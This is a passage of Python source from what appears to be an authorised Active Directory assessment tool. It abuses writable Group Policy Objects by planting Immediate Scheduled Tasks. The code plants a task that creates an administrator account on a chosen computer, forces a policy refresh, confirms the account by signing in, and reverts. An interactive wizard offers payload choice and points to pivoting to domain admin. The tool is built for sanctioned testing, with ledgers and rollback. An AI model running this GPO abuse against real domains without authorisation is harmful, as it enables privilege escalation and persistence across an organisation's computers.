        # Benign marker payload — the change is auto-rolled-back before any
        # gpupdate cycle applies it, so this command never executes. It exists
        # only so the plant is a well-formed Immediate Scheduled Task.
        payload = GPOPayload(
            kind="raw_command",
            params={"command": "echo ADscan-attack-path-gpo-immediate-task"},
        )

        print_info(
            "GPO Immediate Scheduled Task: planting (and immediately reverting) "
            f"on {markup_object_label(chosen.display_name or chosen.gpo_object_id)} "
            f"as {mark_sensitive(exec_username, 'user')}, item-targeted to "
            f"{mark_sensitive(filter_netbios, 'host')}."
        )

        service = ExploitationService()
        try:
            result: GPOImmediateTaskResult = run_on_new_loop(
                service.gpo.run_exploit_gpo_immediate_task(
                    ledger=ledger,
                    domain=target_domain,
                    dc_ip=dc_ip,
                    dc_fqdn=dc_fqdn,
                    auth_username=exec_username,
                    auth_password=exec_password,
                    auth_domain=auth_domain,
                    gpo_dn=chosen.gpo_dn,
                    gpo_display_name=chosen.display_name or chosen.gpo_object_id,
                    gpc_path=chosen.gpc_path,
                    payload=payload,
                    filter_computer=filter_netbios,
                    task_name="ADscanPathTask",
                    principal_dn_for_guard=None,
                    shell=shell,
                    # Attack-path execution policy: plant to prove the edge,
                    # then revert inline. GPO application is asynchronous (next
                    # gpupdate), so the chain cannot synchronously wield the
                    # planted access anyway — inline rollback is the only path
                    # with a working automatic undo and leaves no unreverted
                    # destructive change on the client estate.
                    auto_rollback=True,
                )
            )
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_error(
                f"GPO step: Immediate Scheduled Task plant failed: {exc}"
            )
            return False

        if not result.success:
            print_error(
                "GPO step: Immediate Scheduled Task plant failed: "
                f"{(result.error or 'unknown error').strip()}"
            )
            return False

        rollback_note = (
            "planted and reverted"
            if result.rolled_back
            else "planted (rollback recorded in the session ledger)"
        )
        print_info(
            "GPO Immediate Scheduled Task "
            f"{rollback_note} on "
            f"{markup_object_label(chosen.display_name or chosen.gpo_object_id)} "
            f"({len(result.change_ids)} ledger entries). Write access to the GPO "
            "is proven; the task was removed before any computer applied it, so "
            "execution on the target was not observed."
        )
        # Exposure-Validation: the plant proves WRITE access to the GPO, not code
        # execution on the computers it applies to (the task is reverted before
        # any gpupdate cycle runs it). The step is attempted with that cause,
        # never success, so the route reads as reachable but not yet proven.
        from adscan_core.reporting.attack_step_reason_codes import (  # noqa: PLC0415
            ReasonCode,
        )
        from adscan_internal.cli.ace_step_execution import (  # noqa: PLC0415
            record_ace_step_unproven_outcome,
        )

        record_ace_step_unproven_outcome(
            shell,
            reason=(
                "write access to the GPO proven; execution on the target not observed"
            ),
            reason_code=ReasonCode.WRITE_PROVEN_EXECUTION_NOT_OBSERVED.value,
        )
        return False
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_error(f"GPO step crashed: {exc}")
        return False


async def _wait_for_gpo_application(
    shell: Any,
    ctx: "_GpoStepPlantContext",
    *,
    step: Any,
    forcing: bool,
    force_rc: Any,
    window: Any,
    window_detail: dict[str, Any],
    created_user: str,
    created_pwd: str,
):
    """The visible wait for the computer to apply the plant: force, then confirm.

    Order is the contract (founder, 2026-11-26):

    1. when a refresh can be forced, register and run the refresh task and wait
       for it to FINISH (:func:`_trigger_force_refresh` returns only then);
    2. only after the forced refresh finished or failed does the confirmation
       start: no check is sent before that;
    3. a failed force is stated on the wait's status line with its reason and
       recorded on the step, and the wait falls back to the computer's normal
       Group Policy cycle;
    4. the confirmation looks the account up before signing in where it can (a
       DC's created account is in the directory) and signs in as a domain
       account on a DC, as a host-local account on a member.
    """
    from adscan_core.scan_control.visible_wait import visible_wait  # noqa: PLC0415
    from adscan_internal.services.exploitation.gpo_applies_to import (  # noqa: PLC0415
        confirm_local_admin_appeared,
        force_failure_reason,
        forced_refresh_status,
        gpo_wait_copy,
    )
    from adscan_internal.services.exploitation.gpo_force_refresh import (  # noqa: PLC0415
        refresh_trace_line,
        result_code_hex,
    )

    # The wait is the one silent stretch of this step (minutes while the
    # computer applies the policy), so it goes through the visible-wait
    # SSOT: what is awaited, the cap, how to skip, the clock, the outcome.
    host_label = mark_sensitive(
        ctx.filter_netbios or ctx.filter_dns or ctx.target_ip or "the target",
        "hostname",
    )
    copy = gpo_wait_copy(
        host_label=host_label,
        forcing=forcing,
        interval_minutes=window.interval_minutes,
        max_offset_minutes=window.max_offset_minutes,
        is_dc=ctx.target_is_dc,
        default_window=window.source != "configured",
    )
    with visible_wait(
        copy.what,
        cap_seconds=_gpo_applies_to_wait_cap_seconds(shell),
        step=step,
        details=copy.details,
    ) as wait:
        # When the strategy is to FORCE the refresh, trigger it once (a
        # short-lived gpupdate /force task on the target, run by the
        # resolved administrator actor, ledgered and removed) before
        # polling, so a long-window computer applies the change promptly.
        # An attacker would simply wait the window; the proof is unchanged.
        if forcing:
            wait.set_status(copy.forcing_status)
            triggered = False
            force_error = ""
            force_outcome = None
            force_started = time.monotonic()
            try:
                force_outcome = await _trigger_force_refresh(shell, ctx, force_rc)
                # "Forced" means the task ran to its end AND reported success;
                # the checks below start only now, never while it still runs.
                triggered = bool(getattr(force_outcome, "refreshed", False))
                force_error = str(getattr(force_outcome, "error", "") or "")
            except Exception as exc:  # noqa: BLE001 - a failed force falls back to waiting
                print_exception(exception=exc)
                force_error = str(exc)
            force_registered = bool(getattr(force_outcome, "triggered", False))
            force_completed = bool(getattr(force_outcome, "completed", False))
            force_code = getattr(force_outcome, "result_code", None)
            # Decision log: who forced it, whether the task was registered, was
            # seen to finish, its result code and its removal.
            print_info_debug(
                refresh_trace_line(
                    force_outcome,
                    host=str(host_label),
                    actor=str(
                        mark_sensitive(str(getattr(force_rc, "username", "") or ""), "user")
                    ),
                    actor_kind=str(getattr(force_rc, "role", "") or ""),
                    waited_seconds=time.monotonic() - force_started,
                    error=force_error,
                )
            )
            # A failed force is never silent: the operator reads why on
            # the wait's status line, the raw error goes to the debug
            # log, and the step records it (the client sentence then
            # never says ADscan triggered a refresh it did not).
            failure = "" if triggered else force_failure_reason(force_error)
            window_detail["force_triggered"] = triggered
            window_detail["force_registered"] = force_registered
            window_detail["force_completed"] = force_completed
            if force_code is not None:
                window_detail["force_result_code"] = int(force_code)
            if force_registered and force_completed and not triggered:
                force_error = force_error or (
                    f"the refresh task finished with result {result_code_hex(force_code)}"
                )
            if not triggered:
                window_detail["force_failure"] = failure
                raw = force_error[:300].replace("[", "(").replace("]", ")")
                print_info_debug(
                    "GPOImmediateTask forced refresh failed: run_as="
                    f"{mark_sensitive(str(getattr(force_rc, 'username', '') or ''), 'user')} "
                    f"reason={failure!r} raw={raw!r}"
                )
            wait.set_status(
                forced_refresh_status(
                    host_label,
                    triggered=triggered,
                    reason=failure,
                    registered=force_registered,
                    completed=force_completed,
                    result_code=force_code,
                )
            )

        # The poll sleeps through the wait so the clock ticks and a stop lands
        # within a second; its deadline is what is left of the cap.
        outcome = await confirm_local_admin_appeared(
            **_created_account_confirm_kwargs(ctx, created_user, created_pwd),
            deadline_seconds=max(1.0, wait.remaining()),
            should_stop=wait.should_stop,
            sleep=wait.asleep,
        )
        if outcome.observed:
            wait.observed(f"{host_label} applied the policy")
        elif not outcome.stopped:
            wait.gave_up("ADscan checks once more before removing its change.")
        return outcome


def run_gpo_applies_to_step(
    shell: Any,
    context: Any,
    *,
    target_dn: str | None = None,
    target_object_id: str | None = None,
):
    """Execute the GPOImmediateTask step: plant, wait, confirm local admin, revert.

    The GPOImmediateTask edge (GPO -> Computer) is where the writable-GPO technique
    is PROVEN: this is the ONE place that plants, so the control step onto the
    GPO never plants when a GPOImmediateTask edge follows it (no double plant by
    construction). It plants an item-targeted Immediate Scheduled Task
    (``add_local_admin``, ``auto_rollback=False``) scoped to the one chosen
    computer, waits a bounded time for that computer's next policy refresh,
    confirms the local administrator by authenticating to the host as it,
    records the runtime membership and stores the credential ONLY when the
    account was observed, and ALWAYS reverts what landed through the cleanup
    account: on a failure the account and the plant at once; on a confirmed
    success the plant at once and the account at the END of the route, so the
    route's next step can authenticate as it (``route_deferred_reverts``; a run
    that dies first leaves the written-ahead ledger entry to the next session's
    interrupted-change recovery). Its credential is retired with it.

    The sequencing is the tested pure core
    (:func:`adscan_internal.services.exploitation.gpo_applies_to.execute_gpo_applies_to`);
    this binds it to the real directory/host operations. The plant is ledgered
    before the wait starts, so a crash or a stop between plant and revert leaves
    an entry the session's final revert pass can undo. Returns a
    :class:`GpoAppliesToResult`; the caller settles both the GPOImmediateTask step
    and the preceding control step from its status mapping.
    """
    from adscan_core.async_bridge import run_on_new_loop  # noqa: PLC0415
    from adscan_core.scan_control import scan_control  # noqa: PLC0415
    from adscan_core.scan_policy.settings import (  # noqa: PLC0415
        gpo_applies_to_wait_cap_minutes,
    )
    from adscan_internal.services.exploitation.gpo_applies_to import (  # noqa: PLC0415
        ConfirmOutcome,
        PlantOutcome,
        PublicationVerdict,
        RevertDiagnostics,
        execute_gpo_applies_to,
        generate_local_admin_credential,
        not_executed_result,
    )
    from adscan_internal.services.gpo_immediate_task_service import (  # noqa: PLC0415
        GPOPayload,
    )

    ctx = _resolve_gpo_step_plant_context(
        shell, context, target_dn=target_dn, target_object_id=target_object_id
    )
    if ctx is None:
        # The prologue already reported the precise cause (no workspace, GPO not
        # resolvable, no target computer, ...). Fail honestly.
        return _gpo_applies_to_failed("the GPO step could not be set up for execution")

    # ── Pre-plant gate: derive the target's refresh window and decide ────────
    # A change ADscan cannot verify within the policy's wait cap is never
    # planted; the step is declared not executed with the precise reason.
    window = _derive_target_refresh_window(
        shell, ctx.target_domain, ctx.target_node_id, ctx.target_is_dc
    )
    cap_minutes = gpo_applies_to_wait_cap_minutes(shell)
    window_detail = dict(window.to_detail())
    window_detail["cap_minutes"] = int(cap_minutes)
    window_detail["target_is_dc"] = ctx.target_is_dc

    # Forcing the refresh (the Invoke-GPUpdate equivalent) needs the policy to
    # allow it AND an administrator actor on the target; resolve the actor first
    # so the strategy knows whether force is possible.
    from adscan_core.scan_policy.settings import (  # noqa: PLC0415
        force_gpo_refresh_enabled,
    )
    from adscan_internal.services.gpo_refresh_window import refresh_strategy  # noqa: PLC0415

    force_enabled = force_gpo_refresh_enabled(shell)
    force_actor, force_rc = (
        _resolve_force_refresh_actor(shell, ctx) if force_enabled else (None, None)
    )
    strategy = refresh_strategy(
        window,
        cap_minutes=cap_minutes,
        force_enabled=force_enabled,
        admin_actor_available=force_actor is not None,
        target_is_dc=ctx.target_is_dc,
        target_reachable=ctx.target_reachable,
    )
    window_detail["strategy"] = strategy.mode
    if force_actor is not None:
        window_detail["forced_by_assessment_account"] = bool(force_actor.controlled_by_assessment)
    print_info_debug(
        "GPOImmediateTask window: "
        f"is_dc={ctx.target_is_dc} source={window.source} "
        f"interval={window.interval_minutes}m offset={window.max_offset_minutes}m "
        f"margin={window.margin_minutes}m max_to_apply={window.max_to_apply_minutes}m "
        f"cap={cap_minutes}m bg_disabled={window.background_disabled} "
        f"confirmed={window.confirmed} setting_gpo={window.setting_gpo!r} "
        f"target_reachable={ctx.target_reachable} force_enabled={force_enabled} "
        f"force_actor={(force_actor.kind if force_actor else None)!r} "
        f"strategy={strategy.mode} reason={strategy.reason!r}"
    )
    if strategy.mode == "not_executed":
        return not_executed_result(
            reason=strategy.reason,
            target_host=ctx.filter_dns or ctx.filter_netbios or ctx.target_ip,
            window_detail=window_detail,
        )

    created_user, created_pwd = generate_local_admin_credential()
    # What the revert needs from the plant: the plant's own undo (the GPO item),
    # the write-ahead ledger entry of the account the payload creates, and
    # whether that account was observed (proven created).
    plant_state: dict[str, Any] = {"undo": None, "account_change_id": "", "observed": False}

    async def _plant() -> PlantOutcome:
        service = ExploitationService()
        result = await service.gpo.run_exploit_gpo_immediate_task(
            ledger=ctx.ledger,
            domain=ctx.target_domain,
            dc_ip=ctx.dc_ip,
            dc_fqdn=ctx.dc_fqdn,
            auth_username=ctx.exec_username,
            auth_password=ctx.exec_password,
            auth_domain=ctx.auth_domain,
            gpo_dn=ctx.chosen.gpo_dn,
            gpo_display_name=ctx.chosen.display_name or ctx.chosen.gpo_object_id,
            gpc_path=ctx.chosen.gpc_path,
            payload=GPOPayload(
                kind="add_local_admin",
                params={"username": created_user, "password": created_pwd},
            ),
            filter_computer=ctx.filter_netbios,
            task_name="ADscanPathTask",
            principal_dn_for_guard=None,
            shell=shell,
            # The GPOImmediateTask step proves EXECUTION: the plant must persist for
            # the target's next gpupdate, so it is NOT auto-reverted. The step's
            # own revert (below) undoes it through the cleanup account after the
            # confirm, or the session's final revert pass does if we crash.
            auto_rollback=False,
        )
        change_ids = list(result.change_ids or ())
        if result.success:
            plant_state["undo"] = getattr(result, "undo", None)
            # The task on the GPO will create an administrator on the target at
            # its next refresh, so the account is a change in the client's estate
            # from this moment: write its ledger entry now with the native removal
            # instruction as the floor, so a crash before the revert still leaves
            # the client an actionable entry.
            cid = _register_created_account_change(ctx, created_user)
            if cid:
                plant_state["account_change_id"] = cid
                change_ids.append(cid)
        return PlantOutcome(
            written=bool(result.success),
            change_ids=change_ids,
            error=(result.error or "").strip(),
        )

    async def _verify_publication() -> PublicationVerdict:
        # Read the plant back from the policy store (read-only) before any wait:
        # the task item must be present, the GPO version must have advanced
        # consistently (directory versionNumber == gpt.ini Version, CSE
        # registered), and, for a distinct reachable target DC, it must have
        # replicated there. An unreadable item/version is inconclusive (proceed);
        # a DEFINITIVE failure settles the step attempted with the precise reason.
        return await _gpo_publication_verdict(ctx, created_user)

    def _make_confirm(step):
        async def _confirm() -> ConfirmOutcome:
            return await _wait_for_gpo_application(
                shell,
                ctx,
                step=step,
                forcing=strategy.mode == "force" and force_rc is not None,
                force_rc=force_rc,
                window=window,
                window_detail=window_detail,
                created_user=created_user,
                created_pwd=created_pwd,
            )

        return _confirm

    async def _revert_diagnostics() -> RevertDiagnostics:
        # Read-only, BEFORE deleting: is the created account present on the
        # target now (the task ran, confirmation came late), and is our item
        # still in the GPO (did the write persist)? Best-effort; unknown stays
        # None so the sequencer falls to the honest "not observed" outcome.
        item_present = await _gpo_read_back_item_present(ctx, created_user)
        account_present = await _gpo_account_present_now(ctx, created_user, created_pwd)
        return RevertDiagnostics(
            account_present=account_present,
            item_present=item_present,
            confirming_dc=(ctx.dc_fqdn if ctx.target_is_dc else ""),
        )

    def _record_success() -> None:
        # Only ever called after the account was observed.
        #
        # On a DOMAIN CONTROLLER there is no local account database: the account
        # the task created is a domain account in the domain's
        # BUILTIN\Administrators. That is a runtime group membership, recorded
        # through the membership SSOT against the group resolved by SID (its
        # name is the directory's own, never the English one), and it is what
        # the route's next step (Administrators -> DCSync) reads.
        #
        # On a MEMBER the payload adds the account to that one computer's local
        # Administrators: a host-local admin edge, never a domain-wide group
        # (recording the latter would corrupt downstream reach).
        #
        # Both are retired with the account at the end of the route
        # (``_delete_created_account_and_retire_credential``).
        if ctx.target_is_dc:
            _record_created_dc_administrator(shell, ctx, created_user)
        else:
            from adscan_internal.services.membership_snapshot import (  # noqa: PLC0415
                add_runtime_admin_to_edge,
            )

            add_runtime_admin_to_edge(
                shell,
                ctx.target_domain,
                username=created_user,
                host_identifier=ctx.target_ip or ctx.filter_dns or ctx.filter_netbios,
                target_hostname=ctx.filter_dns or ctx.filter_netbios,
                source="gpoimmediatetask",
            )
        _store_gpo_local_admin_credential(shell, ctx, created_user, created_pwd)
        plant_state["observed"] = True
        _record_account_observed_at(ctx, str(plant_state.get("account_change_id") or ""))

    async def _revert() -> bool:
        return await _revert_gpo_applies_to(
            shell,
            ctx=ctx,
            created_user=created_user,
            created_pwd=created_pwd,
            plant_state=plant_state,
        )

    async def _release_plant() -> bool:
        # Confirmed: undo the GPO item NOW (the policy must stop re-applying the
        # task on every refresh) and keep the administrator for the route's
        # next steps; its deletion is owed at the route's end.
        gpo_ok = await _undo_gpo_plant(plant_state)
        _schedule_created_account_route_end_revert(
            shell,
            ctx,
            created_user=created_user,
            created_pwd=created_pwd,
            plant_state=plant_state,
        )
        return gpo_ok

    # The wait for the target to apply the change is a scan-control long step:
    # Ctrl+C / a web stop offers "skip this step", which settles it attempted
    # (operator stop) and ALWAYS runs the revert. The confirm poll checks
    # ``should_stop`` each iteration.
    label = "Waiting for Group Policy to apply on the target"
    try:
        with scan_control().step(
            "gpo_applies_to_wait",
            label=label,
            long=True,
            unit="minutes",
            domain=ctx.target_domain,
        ) as step:
            result = run_on_new_loop(
                execute_gpo_applies_to(
                    username=created_user,
                    target_host=ctx.filter_dns or ctx.target_ip,
                    plant=_plant,
                    verify_publication=_verify_publication,
                    confirm=_make_confirm(step),
                    record_success=_record_success,
                    revert=_revert,
                    release_plant=_release_plant,
                    revert_diagnostics=_revert_diagnostics,
                    window_detail=window_detail,
                )
            )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_error(f"GPO step crashed: {exc}")
        return _gpo_applies_to_failed(f"the GPO step crashed: {exc}")

    # Timing evidence: the window, the wait cap, and the observed time-to-apply
    # (plant -> publication -> account observed). Internal (debug log + step
    # notes for the lab/telemetry); the client sentence is only the window one.
    print_info_debug(
        "GPOImmediateTask timing: "
        f"reach_status={result.reach_step_status} reason={result.reason_code!r} "
        f"writing_dc={result.writing_dc!r} confirming_dc={result.confirming_dc!r} "
        f"published_after={result.published_after_seconds}s "
        f"observed_after={result.observed_after_seconds}s reverted={result.reverted}"
    )
    result.window_detail = window_detail
    if (
        plant_state.get("found")
        and result.reach_step_status == "attempted"
        and result.reason_code
        in (
            ReasonCode.GPO_REFRESH_NOT_OBSERVED_IN_WINDOW.value,
            ReasonCode.GPO_CHECKS_ENDED_BEFORE_REFRESH_WINDOW.value,
        )
    ):
        # The wait never saw the account, but the cleanup found and removed it:
        # the policy applied. Still attempted (no sign-in proved its rights),
        # and never worded as "not observed" or "did not apply".
        result.reason_code = ReasonCode.GPO_ACCOUNT_FOUND_AT_CLEANUP.value
    if result.account_kept_for_route:
        result.created_password = created_pwd
    return result


def _run_wizard(shell: Any) -> bool:  # noqa: PLR0911,PLR0912,PLR0915
    domain = (getattr(shell, "current_domain", None) or "").strip()
    if not domain:
        print_error(
            "No active domain. Set one with the workspace selector before "
            "running exploit-gpo-abuse."
        )
        return False

    creds = _resolve_active_credential(shell, domain)
    if creds is None:
        print_error(
            "Active credential is incomplete (need username + password + DC IP "
            f"for domain {mark_sensitive(domain, 'domain')})."
        )
        return False
    domain, username, password, dc_ip = creds
    dc_fqdn = _resolve_dc_fqdn(shell, domain) or dc_ip
    domain_dn = ",".join(f"DC={p}" for p in domain.split(".") if p)

    workspace_dir = _resolve_workspace_dir(shell)
    if workspace_dir is None:
        print_error(
            "No active workspace. Load one with the workspace selector before "
            "running exploit-gpo-abuse. ADscan reads writable-GPO findings from "
            "the workspace attack graph populated by the LDAP collector."
        )
        return False

    # ---- Phase 1: pre-flight -------------------------------------------------
    _console.print(
        Panel(
            (
                f"Domain:   [bold]{mark_sensitive(domain, 'domain')}[/bold]\n"
                f"User:     [bold]{mark_sensitive(username, 'user')}[/bold]\n"
                f"DC:       [bold]{mark_sensitive(dc_fqdn, 'host')} "
                f"({mark_sensitive(dc_ip, 'ip')})[/bold]"
            ),
            title="Checking viability",
            border_style=COLOR_STEEL,
        )
    )

    # ---- Phase 2: filter writable GPOs from the attack graph ----------------
    print_info("Searching writable GPOs in the workspace attack graph.")
    candidates: list[WritableGPOCandidate] = []
    try:
        with Progress(
            SpinnerColumn(),
            TextColumn("[progress.description]{task.description}"),
            transient=True,
            console=_console,
        ) as progress:
            progress.add_task(
                "Filtering attack_graph.json (linked-only).", total=None
            )
            candidates = run_on_new_loop(
                discover_writable_gpos(
                    workspace_dir=workspace_dir,
                    domain=domain,
                    principal=username,
                    include_unlinked=False,
                )
            )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_error(f"GPO filter failed: {exc}")
        return False

    if not candidates:
        if _prompt_events.ask_as("gpo_abuse_handler.run_wizard.no_linked_writable_gpo", Confirm.ask)(
            "No linked writable GPO found. Also search unlinked GPOs "
            "(wider surface, no immediate impact)?",
            default=False,
        ):
            try:
                candidates = run_on_new_loop(
                    discover_writable_gpos(
                        workspace_dir=workspace_dir,
                        domain=domain,
                        principal=username,
                        include_unlinked=True,
                    )
                )
            except Exception as exc:  # noqa: BLE001
                telemetry.capture_exception(exc)
                print_exception(exception=exc)
                print_error(f"GPO filter (unlinked pass) failed: {exc}")
                return False

    # Scan policy (spec 2026-11-04 § 7.2 S6, decision D-12): planting an
    # Immediate Scheduled Task exercises the ACL right that grants write access
    # to the GPO. A GPO is offered only when one of its granting rights is a
    # technique the policy allows; when the policy leaves none, the wizard
    # refuses through the enforcement SSOT and stops.
    candidates, refused = _filter_gpo_candidates_by_scan_policy(shell, candidates)
    if refused and not candidates:
        return False

    if not candidates:
        _console.print(
            Panel(
                "No writable GPO found. There is no GPO abuse vector from "
                "this principal.\n\n"
                "If you expected results, confirm the LDAP collector ran "
                "against this domain and that the ACL scope was enabled.",
                title="Discovery empty",
                border_style=COLOR_AMBER,
            )
        )
        return False

    candidates_tuple: tuple[WritableGPOCandidate, ...] = tuple(candidates)

    # ---- Phase 3: results table --------------------------------------------
    _console.print(_build_results_table(candidates_tuple, domain_dn))

    # ---- Phase 4: selection -------------------------------------------------
    options: list[str] = []
    for c in candidates_tuple:
        risk, tier0 = _classify_risk(c, domain_dn)
        tag = " [TIER-0]" if tier0 else ""
        options.append(f"{_gpo_short_id(c)} ({len(c.linked_soms)} SOMs, {risk}){tag}")
    options.append("Cancel")

    selected_idx: int | None
    if hasattr(shell, "_questionary_select"):
        selected_idx = _prompt_events.ask_as("gpo_abuse_handler.run_wizard.select_gpo_exploit", shell._questionary_select)(
            "Select the GPO to exploit:",
            options,
            default_idx=0,
        )
    else:
        for i, opt in enumerate(options, start=1):
            _console.print(f"  [{i}] {opt}")
        try:
            selected_idx = (
                _prompt_events.ask_as("gpo_abuse_handler.run_wizard.select_index", IntPrompt.ask)(
                    "Select index",
                    default=1,
                    choices=[str(i) for i in range(1, len(options) + 1)],
                )
                - 1
            )
        except Exception:  # noqa: BLE001
            selected_idx = None

    if selected_idx is None or selected_idx >= len(options) - 1:
        print_info("Cancelled by operator.")
        return False
    chosen: WritableGPOCandidate = candidates_tuple[selected_idx]
    _risk_label, chosen_is_tier0 = _classify_risk(chosen, domain_dn)

    # ---- Phase 5: impact preview -------------------------------------------
    _console.print(_impact_panel(chosen, domain_dn))
    if not _prompt_events.ask_as("gpo_abuse_handler.run_wizard.continue_will_modify_sysvol", Confirm.ask)(
        "Continue? This will modify SYSVOL and LDAP on this DC.",
        default=False,
    ):
        print_info("Cancelled by operator.")
        return False

    # ---- Phase 6: payload wizard -------------------------------------------
    payload = _payload_wizard(username)
    if payload is None:
        print_info("Cancelled by operator.")
        return False
    if payload.kind == "add_local_admin" and not _local_admin_payload_permitted(
        shell, domain=domain, payload=payload, linked_to_domain_controllers=chosen_is_tier0
    ):
        return False

    _console.print(
        Panel(
            (
                f"[bold]Payload:[/bold] {payload.kind}\n"
                f"[bold]Command:[/bold] {mark_sensitive(_payload_command_preview(payload), 'cmd')}"
            ),
            title="Final payload",
            border_style=COLOR_STEEL,
        )
    )
    if not _prompt_events.ask_as("gpo_abuse_handler.run_wizard.confirm_payload", Confirm.ask)("Confirm payload?", default=False):
        print_info("Cancelled by operator.")
        return False

    # ---- Phase 6b: OPSEC briefing + severity-matched gate ------------------
    _print_gpo_preflight_warning(
        chosen=chosen, payload=payload, tier0=chosen_is_tier0
    )

    if chosen_is_tier0:
        # Severe action: require typing the GPO short id to proceed. This
        # mirrors the "severe = require resource name input" pattern from the
        # TUI dialogs table; it cannot be bypassed by reflex.
        short_id = _gpo_short_id(chosen)
        confirmation = _prompt_events.ask_as("gpo_abuse_handler.run_wizard.will_compromise_every_domain", Prompt.ask)(
            f"This will compromise every Domain Controller in {domain}. "
            f"Type the GPO name to proceed",
            default="",
        )
        if (confirmation or "").strip() != short_id:
            print_info("Cancelled (GPO name not confirmed).")
            return False

    # ---- Phase 7: dry-run ---------------------------------------------------
    if _prompt_events.ask_as("gpo_abuse_handler.run_wizard.run_dry_run_first", Confirm.ask)(
        "Run a dry-run first? (recommended on first use against this GPO)",
        default=True,
    ):
        _print_dry_run(chosen, payload, domain_dn)
        if not _prompt_events.ask_as("gpo_abuse_handler.run_wizard.apply_real", Confirm.ask)("Apply for real now?", default=False):
            print_info("Cancelled after dry-run.")
            return False

    # ---- Phase 8: execution -------------------------------------------------
    ledger = ledger_or_warn(shell)
    if ledger is None:
        print_error(
            "No environment_change_ledger on the active session. The "
            "wizard requires an active workspace to record changes."
        )
        return False

    # Item-level targeting: scope the task to one computer the GPO reaches.
    wizard_target = resolve_single_target_computer(shell, domain, chosen.gpo_object_id)
    if wizard_target is None:
        first_affected = next(iter(chosen.affected_computers), "")
        if not first_affected:
            print_error(
                "This GPO reaches no computer, so the task cannot be item-targeted "
                "to a single host; refusing to plant."
            )
            return False
        wizard_netbios = str(first_affected).split("@", 1)[0].split(".", 1)[0].rstrip("$")
    else:
        wizard_netbios = wizard_target[0]
    print_info(
        f"The task will be item-targeted to {mark_sensitive(wizard_netbios, 'host')} "
        "(runs on that one computer only)."
    )

    service = ExploitationService()

    result: GPOImmediateTaskResult | None = None
    try:
        with Progress(
            SpinnerColumn(),
            TextColumn("[progress.description]{task.description}"),
            transient=False,
            console=_console,
        ) as progress:
            task = progress.add_task(
                "Planting Immediate Scheduled Task.", total=None
            )
            result = run_on_new_loop(
                service.gpo.run_exploit_gpo_immediate_task(
                    ledger=ledger,
                    domain=domain,
                    dc_ip=dc_ip,
                    dc_fqdn=dc_fqdn,
                    auth_username=username,
                    auth_password=password,
                    auth_domain=domain,
                    gpo_dn=chosen.gpo_dn,
                    gpo_display_name=chosen.display_name or chosen.gpo_object_id,
                    gpc_path=chosen.gpc_path,
                    payload=payload,
                    filter_computer=wizard_netbios,
                    principal_dn_for_guard=None,
                    shell=shell,
                    auto_rollback=False,
                )
            )
            progress.update(task, completed=1)
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        # Cause-mapped failure: try to surface common root causes inline so the
        # operator knows where to look without diving into the workspace logs.
        message = str(exc).lower()
        if "logon_denied" in message or "access_denied" in message or "logondenied" in message:
            hint = (
                "Likely cause: the principal does not actually hold "
                "WriteDACL / GenericAll on this GPO at runtime. Re-run the "
                "LDAP collector to refresh ACL state."
            )
        elif "smb" in message and ("disconnected" in message or "timeout" in message):
            hint = (
                "Likely cause: SYSVOL write was interrupted (SMB transport). "
                "Re-run after verifying network reachability to the DC."
            )
        else:
            hint = "Inspect the workspace log for the underlying error."
        _console.print(
            Panel(
                f"[bold {COLOR_CRIMSON}]Plant failed[/bold {COLOR_CRIMSON}]\n\n"
                f"Reason: {exc}\n"
                f"Hint:   {hint}",
                title=f"[bold {COLOR_CRIMSON}]GPO abuse failed[/bold {COLOR_CRIMSON}]",
                border_style=COLOR_CRIMSON,
            )
        )
        return False

    if not result.success:
        message = (result.error or "unknown error").strip()
        lowered = message.lower()
        if "logon_denied" in lowered or "access" in lowered and "deni" in lowered:
            hint = (
                "Likely cause: stale ACL state in the workspace. Re-run the "
                "LDAP collector and try again."
            )
        elif "version" in lowered or "schema" in lowered:
            hint = "Likely cause: gpt.ini / versionNumber merge conflict on the GPO."
        else:
            hint = "Inspect the workspace log for the underlying error."
        _console.print(
            Panel(
                f"[bold {COLOR_CRIMSON}]Plant failed[/bold {COLOR_CRIMSON}]\n\n"
                f"Reason: {message}\n"
                f"Hint:   {hint}",
                title=f"[bold {COLOR_CRIMSON}]GPO abuse failed[/bold {COLOR_CRIMSON}]",
                border_style=COLOR_CRIMSON,
            )
        )
        return False

    # ---- Phase 9: post-exploitation panel ----------------------------------
    ledger_id = result.change_ids[-1] if result.change_ids else "(no ledger id)"
    affected_preview = "\n".join(f"  - {s}" for s in chosen.linked_soms[:20])
    if len(chosen.linked_soms) > 20:
        affected_preview += f"\n  ...+{len(chosen.linked_soms) - 20} more"
    _console.print(
        Panel(
            (
                f"[bold {COLOR_SAGE}]✓ Immediate Scheduled Task planted.[/bold {COLOR_SAGE}]\n\n"
                f"[bold]GPO:[/bold]       {_gpo_short_id(chosen)} "
                f"({chosen.gpo_object_id})\n"
                f"[bold]Task:[/bold]      {result.task_name}\n"
                f"[bold]Changes:[/bold]   {len(result.change_ids)} ledger entries\n\n"
                f"[bold]Next execution window[/bold]\n"
                f"  Next `gpupdate /force` on affected hosts, or the\n"
                f"  background refresh cycle (every 90-120 minutes), or the\n"
                f"  next machine logon.\n\n"
                f"[bold]Affected SOMs[/bold]\n{affected_preview or '  (none)'}\n\n"
                f"[bold]Next:[/bold] roll back inline OR pivot to the planted "
                f"local admin / shell on the affected hosts."
            ),
            title=f"[bold {COLOR_SAGE}]Post-exploitation[/bold {COLOR_SAGE}]",
            border_style=COLOR_SAGE,
        )
    )
    _console.print(
        Panel(
            (
                f"[bold]Ledger entry id:[/bold]    {ledger_id}\n"
                f"[bold]Inline rollback:[/bold]    exploit-gpo-rollback {ledger_id}\n"
                f"[bold]Workspace ledger:[/bold]   "
                f"{getattr(shell, 'current_workspace_dir', '') or '(unknown)'}\n\n"
                "If you keep the persistence active to escalate to DA, the "
                "deferred rollback will run at session end unless you invoke "
                "it manually first."
            ),
            title=f"[bold {COLOR_AMBER}]Rollback[/bold {COLOR_AMBER}]",
            border_style=COLOR_AMBER,
        )
    )

    # ---- Phase 10: rollback prompt -----------------------------------------
    # Cleanup confirmation: explicitly show what will be UNDONE so the operator
    # is not guessing what "rollback" entails.
    _console.print(
        Panel(
            (
